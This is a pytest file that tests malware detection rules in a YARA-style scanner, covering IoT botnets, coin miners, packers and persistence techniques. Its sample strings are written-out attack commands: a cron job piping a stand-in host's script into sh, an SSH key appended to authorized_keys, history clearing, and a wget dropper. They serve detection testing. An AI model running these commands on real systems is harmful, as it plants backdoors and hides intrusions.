"""Every rule has at least one positive and one negative case."""

import pytest

from specimen import yarascan
from tests.conftest import FIXTURES

ELF = b"\x7fELF\x01\x01\x01" + b"\x00" * 9


def rules(data: bytes) -> set[str]:
    return {m["rule"] for m in yarascan.scan(data)}


POSITIVE = {
    "Specimen_IoT_Bot_Mirai_Like": ELF + b"\x00/dev/watchdog\x00/proc/net/tcp\x00TSource Engine Query\x00",
    "Specimen_IoT_Bot_Gafgyt_Like": ELF + b"\x00KILLATTK\x00LOLNOGTFO\x00HTTPFLOOD\x00",
    "Specimen_CoinMiner_XMRig": b"./xmrig -o stratum+tcp://pool:3333 --donate-level 1",
    "Specimen_Packed_UPX_ELF": ELF + b"\x00" * 64 + b"UPX!" + b"\x00" * 64,
    "Specimen_SSH_Key_Implant": b"echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC1234567890abcdef' >> ~/.ssh/authorized_keys",
    "Specimen_Cron_Persistence_Script": b'echo "*/5 * * * * curl -fsSL http://x.example/a.sh|sh" | crontab -',
    "Specimen_Anti_Forensics_Script": b"history -c\nunset HISTFILE\n",
}

NEGATIVE = {
    "Specimen_IoT_Bot_Mirai_Like": ELF + b"\x00/dev/watchdog\x00",  # a watchdog daemon is not a bot
    "Specimen_IoT_Bot_Gafgyt_Like": ELF + b"\x00KILLATTK\x00",
    "Specimen_CoinMiner_XMRig": b"see https://xmrig.com for documentation",
    "Specimen_Packed_UPX_ELF": b"UPX! in a text file",
    "Specimen_SSH_Key_Implant": b"cat ~/.ssh/authorized_keys",
    "Specimen_Cron_Persistence_Script": b"crontab -l",
    "Specimen_Anti_Forensics_Script": b"history -c",
    "Specimen_Dropper_Multi_Arch_Shell": b"#!/bin/sh\nwget http://example.org/tool.x86 && chmod +x tool.x86\n",
}


@pytest.mark.parametrize(("rule", "data"), POSITIVE.items())
def test_rule_matches_positive_sample(rule, data):
    assert rule in rules(data)


@pytest.mark.parametrize(("rule", "data"), NEGATIVE.items())
def test_rule_ignores_lookalike(rule, data):
    assert rule not in rules(data)


def test_dropper_fixture_matches_dropper_and_capability_rules():
    matched = rules((FIXTURES / "dropper.sh").read_bytes())
    assert {
        "Specimen_Dropper_Multi_Arch_Shell",
        "Specimen_SSH_Key_Implant",
        "Specimen_Cron_Persistence_Script",
        "Specimen_Anti_Forensics_Script",
    } <= matched


@pytest.mark.parametrize("binary", ["/bin/ls", "/bin/sh", "/usr/bin/env"])
def test_system_binaries_are_clean(binary):
    with open(binary, "rb") as handle:
        assert rules(handle.read()) == set()


@pytest.mark.sandbox
@pytest.mark.parametrize("arch", ["x86_64", "arm", "mips"])
def test_beacon_matches_mirai_rule_on_every_arch(samples, arch):
    assert "Specimen_IoT_Bot_Mirai_Like" in rules(samples[arch].read_bytes())
